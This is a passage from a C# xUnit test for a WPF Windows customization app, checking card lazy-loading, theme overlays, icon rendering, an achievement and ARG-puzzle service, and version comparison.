                int totalCompat = payload.Tweaks.Count(tw => tw.Compatible);
                Assert.True(totalCompat > 30);
                ThemeManager.Apply(new AppCustomization { ThemeId = "obsidian-violet", AccentHex = "#A58BFF", AnimationSpeed = "off" }, force: true);
                hostWin.Width = 1000;
                hostWin.Height = 650;
                var tweaksView = new WinTweakStudio.Views.TweaksView(state);
                hostWin.Content = tweaksView;
                Pump(160);
                hostWin.UpdateLayout();
                var cardsPanel = (System.Windows.Controls.WrapPanel)tweaksView.FindName("CardsPanel");
                var cardsScroll = (System.Windows.Controls.ScrollViewer)tweaksView.FindName("CardsScroll");
                var loadHint = (System.Windows.Controls.TextBlock)tweaksView.FindName("LoadMoreHint");
                int initialCount = cardsPanel.Children.Count;
                Assert.True(initialCount > 0 && initialCount < totalCompat, $"Expected partial initial batch, got {initialCount}/{totalCompat}");
                Assert.Equal(System.Windows.Visibility.Visible, loadHint.Visibility);
                foreach (System.Windows.UIElement child in cardsPanel.Children)
                    Assert.Equal(1.0, child.Opacity, precision: 3);

                cardsScroll.ScrollToEnd();
                Pump(120);
                hostWin.UpdateLayout();
                Assert.True(cardsPanel.Children.Count > initialCount, $"Expected more cards after scroll: {cardsPanel.Children.Count} <= {initialCount}");

                // Verify NewYearOverlay toggles strictly with the new-year theme
                var holidayOverlay = new WinTweakStudio.Controls.NewYearOverlay();
                holidayOverlay.AttachWindow(hostWin);
                hostWin.Content = holidayOverlay;
                ThemeManager.Apply(new AppCustomization { ThemeId = "new-year", AccentHex = "#F5C451", AnimationSpeed = "off" }, force: true);
                Pump(40);
                Assert.Equal("new-year", ThemeManager.ActiveThemeId);
                Assert.Equal(System.Windows.Visibility.Visible, holidayOverlay.Visibility);
                ThemeManager.Apply(new AppCustomization { ThemeId = "obsidian-violet", AccentHex = "#A58BFF", AnimationSpeed = "smooth" }, force: true);
                Pump(40);
                Assert.Equal(System.Windows.Visibility.Collapsed, holidayOverlay.Visibility);

                // Verify memory.mts is authoritative for NotificationStyler enabled state (never re-enabled by stale registry)
                var emptyMem = new MemoryFile();
                Assert.False(NotificationStylerService.IsStylerEnabledInMemoryOrRegistry(emptyMem));
                emptyMem.Mods.Add(new WorkshopMod { Id = NotificationStylerService.ModId, Kind = "native_cpp", Enabled = false });
                Assert.False(NotificationStylerService.IsStylerEnabledInMemoryOrRegistry(emptyMem));
                emptyMem.Mods[0].Enabled = true;
                Assert.True(NotificationStylerService.IsStylerEnabledInMemoryOrRegistry(emptyMem));

                // Verify theme-aware dynamic icon rendering generates valid crisp bitmaps & multi-size ICO
                var obsidian = ThemeManager.Presets.First(p => p.Id == "obsidian-violet");
                var cyber = ThemeManager.Presets.First(p => p.Id == "cyber-cyan");
                var iconA = AppIconRenderer.RenderBitmap(obsidian, Color.FromRgb(0x8B, 0x7C, 0xFF), 64);
                var iconB = AppIconRenderer.RenderBitmap(cyber, Color.FromRgb(0x38, 0xBD, 0xF8), 64);
                Assert.Equal(64, iconA.PixelWidth);
                Assert.Equal(64, iconB.PixelWidth);
                var icoBytes = AppIconRenderer.BuildMultiSizeIcoBytes(cyber, Color.FromRgb(0x38, 0xBD, 0xF8), [16, 32, 64]);
                Assert.True(icoBytes.Length > 500);
                Assert.Equal(0, icoBytes[0]);
                Assert.Equal(1, icoBytes[2]);
                Assert.Equal(3, icoBytes[4]);

                // Verify AchievementService: 10 achievements, all 7 rarities, persistence, ARG puzzle
                var achFile = Path.Combine(tempDir, "ach.json");
                var argDir = Path.Combine(tempDir, "arg");
                var ach = new AchievementService(achFile, argDir);
                Assert.Equal(11, AchievementService.Catalog.Count);
                Assert.Equal(7, AchievementService.Catalog.Select(a => a.Rarity).Distinct().Count());
                ach.EvaluateStartup(memPath, "TestCPU · 32 ГБ RAM · TestGPU");
                Assert.True(ach.IsUnlocked("first_meeting"));
                Assert.Contains("TestCPU", ach.GetUnlockedEntry("first_meeting")!.DynamicDescription);
                ach.BindAccountForFutureSync("acc-123", "Tester");
                var reloaded = new AchievementService(achFile, argDir);
                Assert.True(reloaded.IsUnlocked("first_meeting"));
                Assert.Equal("acc-123", reloaded.Store.AccountId);
                Assert.True(reloaded.Store.SyncPending);
                var extracted = reloaded.ExtractArgArchive();
                Assert.True(File.Exists(Path.Combine(extracted, "01_manifest.txt")));
                Assert.True(File.Exists(Path.Combine(extracted, "02_echo.wav")));
                Assert.False(reloaded.SubmitArgPassword("WRONG-KEY", openBrowser: false).Ok);
                Assert.False(reloaded.IsUnlocked("arg_mtp_secret"));
                Assert.True(reloaded.SubmitArgPassword("MTS-ECHO-3301-RICK", openBrowser: false).Ok);
                Assert.True(reloaded.IsUnlocked("arg_mtp_secret"));
                Assert.True(File.Exists(Path.Combine(extracted, "truth.html")));

                // Verify UpdateCheckService semver comparison
                Assert.True(UpdateCheckService.CompareVersion("1.5.0", "1.4.0") > 0);
                Assert.True(UpdateCheckService.CompareVersion("v2.0.0", "1.4.0") > 0);
                Assert.Equal(0, UpdateCheckService.CompareVersion("v1.4.0", "1.4.0"));
                Assert.True(UpdateCheckService.CompareVersion("1.3.9", "1.4.0") < 0);

                ThemeManager.Apply(new AppCustomization { AnimationSpeed = "smooth" }, force: true);
                state.Dispose();
                hostWin.Close();
                disp.InvokeShutdown();
            }
            catch (Exception ex)
            {
                threadEx = ex;
            }
            finally
            {
                try { Directory.Delete(tempDir, true); } catch { }
            }
        });
        t.SetApartmentState(ApartmentState.STA);
        t.Start();
        t.Join(TimeSpan.FromSeconds(20));
        Assert.Null(threadEx);
    }
}
